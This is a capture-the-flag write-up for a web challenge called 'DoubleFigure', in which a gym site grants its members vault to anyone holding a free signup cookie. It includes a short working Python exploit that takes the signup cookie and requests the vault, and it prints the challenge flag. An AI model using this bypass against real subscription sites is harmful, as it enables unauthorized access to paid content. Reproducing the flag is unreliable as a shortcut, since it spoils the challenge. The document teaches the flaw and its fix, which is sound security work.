---
title: "Hack The Holidays CTF 2026: DoubleFigure (Web, Broken Access Control)"
description: "A members-only vault guarded by nothing more than a cookie set at sign-up."
date: 2026-12-28 20:10:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, broken-access-control, authorization]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Broken Access Control |
| **Difficulty** | Easy (75 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{268790358b2cb0989a1576c8675a7e83}` |
| **Solved By** | **0xR3v3ng3r** |

---

### A members-only vault gated by a free signup cookie

**Overview.** DoubleFigure is an online gym: sign up for a membership and you get a members-only vault of class plans and member perks. The word "members-only" raises one simple question: is the vault access really verified server-side, or does it just trust a cookie set at signup?

**Reconnaissance.** The home page offers a "Members" link to `/members/vault` and a "Join" link to `/signup/plan`. So the vault is at `/members/vault`, behind a signup "gate".

![The site structure](/assets/img/posts/hack-the-holidays-2026/doublefigure/fig1_recon.png){: .shadow .rounded-10 }

Direct access to `/members/vault` with nothing is redirected/refused, so there is indeed a gate. But what kind? We look at the signup flow.

**The vulnerability: the signup cookie is enough.** The `/signup/plan` flow (picking a plan) immediately sets a "member" session cookie, before any real payment and without verifying an actual subscription. And `/members/vault` trusts that mere cookie to serve the premium content. In other words, the gate does not check that you paid or that your account has a server-verified premium status: it only checks that you hold a cookie handed out for free at signup. So it is enough to walk `/signup/plan` (which sets a fresh member cookie), then request `/members/vault` directly with that cookie. This is broken access control (CWE-284): access to a "paid/reserved" resource is granted on the basis of a token obtained with no counterpart.

**Flag capture.** With the fresh signup cookie, `/members/vault` answers 200 and shows the members area, including the premium member-perks code:

![Members vault -> flag](/assets/img/posts/hack-the-holidays-2026/doublefigure/fig2_flag.png){: .shadow .rounded-10 }

```
Active plan: premium. Your member perks code:
WEBVERSE{268790358b2cb0989a1576c8675a7e83}
```

**Flag:** `WEBVERSE{268790358b2cb0989a1576c8675a7e83}`

### Final exploit (A to Z)

`exploit.py` walks `/signup/plan` to obtain the member cookie, then requests `/members/vault` directly and extracts the premium perks code (the flag).

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "DoubleFigure" (Hack The Holiday's 2026, EASY, 75 pts)
------------------------------------------------------------------------------
Salle de sport. Le "coffre" reserve aux membres est sur /members/vault. Le flux
d'inscription (/signup/plan) pose IMMEDIATEMENT un cookie de session "membre"
-- sans paiement reel ni verification -- et /members/vault FAIT CONFIANCE a ce
cookie. Il suffit donc de s'inscrire (cookie frais) puis de demander le coffre
directement pour obtenir le code "member perks" premium = le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def main():
    # 1) parcourir le flux d'inscription pour obtenir un cookie de membre "frais"
    S.get(BASE + "/signup/plan", timeout=20)
    # on choisit un plan (le serveur pose le cookie membre sans paiement reel)
    for data in ({"plan": "premium"}, {"plan": "basic"}, {}):
        S.post(BASE + "/signup/plan", data=data, allow_redirects=True, timeout=20)
        # 2) demander le coffre directement avec ce cookie frais
        r = S.get(BASE + "/members/vault", timeout=20)
        m = re.search(r"WEBVERSE\{[^}]+\}", r.text)
        print(f"[*] signup {data} -> /members/vault {r.status_code} {'FLAG!' if m else ''}")
        if m:
            print("\n[+] FLAG :", m.group(0)); return
    # fallback : acces direct
    r = S.get(BASE + "/members/vault", timeout=20)
    m = re.search(r"WEBVERSE\{[^}]+\}", r.text)
    print("\n[+] FLAG :", m.group(0) if m else "(voir /members/vault)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The members-only vault is at `/members/vault`, apparently protected. But the `/signup/plan` flow immediately sets a "member" session cookie with no real payment, and the vault just trusts that cookie. So we sign up (fresh cookie), then request `/members/vault` directly: the server serves the premium content, including the member-perks code, which is the flag.

**The logic behind the challenge.** This is broken access control (CWE-284 / OWASP A01). The design error is conflating "being signed up" with "being entitled to premium content": the server grants access on the mere presence of a free cookie, without checking a genuinely validated subscription status (payment, server-side premium role). It is the same class of flaw as bypassable paywalls: the sensitive resource is served as long as a "plausible" token is present, with no effective authorization. The "easy" challenge illustrates the basics of access auditing: always test direct access to "reserved" resources and understand what the server actually verifies.

**How to fix it.** Access to `/members/vault` must be conditioned on a server-verified authorization: the user must have an active, paid subscription, checked on every request (status in the database, `premium` role), not the mere possession of a cookie set at signup. The session cookie must be signed/opaque and carry no self-declared "rights"; rights are decided server-side. Finally, the premium content (here the perks code) should be rendered only after that authorization check, and ideally secrets should not be static strings served the moment the gate falls. In short: separate authentication (who you are) from authorization (are you allowed), and verify the latter on every access.

---

*Challenge solved by **0xR3v3ng3r***
